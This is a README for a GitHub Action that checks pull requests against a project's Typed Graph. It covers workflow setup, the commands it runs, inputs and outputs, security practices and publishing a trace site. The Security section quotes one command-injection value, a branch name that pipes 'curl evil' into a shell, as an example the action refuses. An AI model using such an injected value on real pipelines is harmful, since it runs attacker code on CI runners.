# Typed Graph check

A GitHub Action that reviews every pull request against the project's typed graph ([Typed Graph](https://typedgraph.org/)). It puts one comment on the pull request, sends findings to code scanning, and fails the check only on findings that must block.

The comment comes from `tg review`:
- the requirements and decisions the change touches, with their tests;
- binding constraints, the coverage the change removes, and the tests to run;
- the typed doc edges it adds or removes;
- drift, expired debt, and trace gaps.

A `decided_by` the pull request adds passes only once that person has approved the pull request.

## Setup

```yaml
# .github/workflows/typed-graph.yml
name: Typed Graph

on:
  pull_request:
  pull_request_review:
    types: [submitted]   # approving reruns the check

permissions:
  contents: read
  pull-requests: write
  security-events: write

jobs:
  typed-graph:
    # A review reruns the check only when it approves: comments and change requests change nothing tg reads.
    if: github.event_name != 'pull_request_review' || github.event.review.state == 'approved'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: Volland/typedgraph/action/check@v1
```

`tg init --integrations github-action` writes this file for you, and `tg upgrade` keeps its pinned version current.

You don't need `fetch-depth: 0`: in a shallow checkout the action fetches the history itself.

## What it runs

1. **History.** In a shallow checkout it fetches the whole history, so `tg drift` can date every edge. With `fetch: merge-base` it fetches only until git finds the merge base with the base branch.
2. **`tg check`.** Its errors block.
3. **`tg validate`.** Only when the project has a schema folder (`Types/`, or `schemaFolder` in `.tg/config.json`). Its errors block.
4. **`tg drift --since origin/<base>`.** Its SARIF is uploaded to code scanning under the category `tg-drift`; `tg validate`'s goes under `tg-validate`.
5. **`tg review --since origin/<base> --approvers <logins>`.** The approvers are the users whose latest review approves the pull request. The Markdown becomes the comment, and the JSON is kept as the `typed-graph-report` artifact.

`tg check` runs first. The other commands then run at the same time, so a pull request waits for the slowest of them, not for their sum. The action does not wait for code scanning to process the uploads, so alerts can appear a few seconds after the job ends.

The comment starts with `<!-- tg:review v1 -->`. The action edits that comment on later pushes, and makes no write at all when the text is unchanged. For pull requests from forks the token cannot write, so the report goes to the job summary and the upload is skipped.

## Inputs

| Input | Default | Meaning |
| --- | --- | --- |
| `version` | the release of this action | `@typedgraph/cli` version, run through `npx` |
| `base` | the pull request's base branch | branch to compare with |
| `strict` | `false` | fail on warnings too |
| `comment` | `true` | keep one comment on the pull request |
| `sarif` | `true` | upload to code scanning |
| `fetch` | `full` | `full` or `merge-base` history in a shallow checkout |
| `working-directory` | `.` | the project root, where `lat.md/` is |
| `token` | `github.token` | token for the comment and the reviews |
| `cli` | | path to a built `tg.mjs`, for testing the CLI itself |

## Outputs

| Output | Meaning |
| --- | --- |
| `blocking` | `true` when a finding blocks: expired debt, an unapproved decision, a requirement left without code, `tg check` or `tg validate` errors |
| `report` | path to the JSON report of `tg review` |

## Security

- **Use `pull_request` and `pull_request_review`.** Never use `pull_request_target` together with a checkout of the pull request: that runs untrusted code with a token that can write.
- **Ask for three permissions only:** `contents: read`, `pull-requests: write` (for the comment) and `security-events: write` (for code scanning).
- **No input is ever spliced into a command.** Every input reaches the scripts as an environment variable, never as `${{ }}` text inside `run:`. Every command runs from an argument array, without a shell. A base branch name such as `"; curl evil | sh; "` is refused before anything runs.
- **No dependencies.** The scripts are plain Node with no packages, and the CLI version is pinned.

## Publish the trace

`tg trace --html` writes which code implements and which tests verify each requirement as a static site, with no scripts. This job publishes it with GitHub Pages:

```yaml
# .github/workflows/trace.yml
name: Requirement trace

on:
  push:
    branches: [main]

permissions:
  contents: read
  pages: write
  id-token: write

jobs:
  trace:
    runs-on: ubuntu-latest
    environment:
      name: github-pages
    steps:
      - uses: actions/checkout@v7
      - run: npx -y @typedgraph/cli trace --html _site --repo-url "$GITHUB_SERVER_URL/$GITHUB_REPOSITORY" --ref "$GITHUB_SHA"
      - uses: actions/upload-pages-artifact@v3
        with:
          path: _site
      - uses: actions/deploy-pages@v4
```

The site shows the text of your specs. For a private repository, check who can open its Pages site first.

## Other CI systems

The action wraps the CLI, so the same checks run anywhere:

```bash
npx -y @typedgraph/cli check
npx -y @typedgraph/cli drift --since origin/main --format sarif > drift.sarif
npx -y @typedgraph/cli review --since origin/main --format markdown > review.md
```
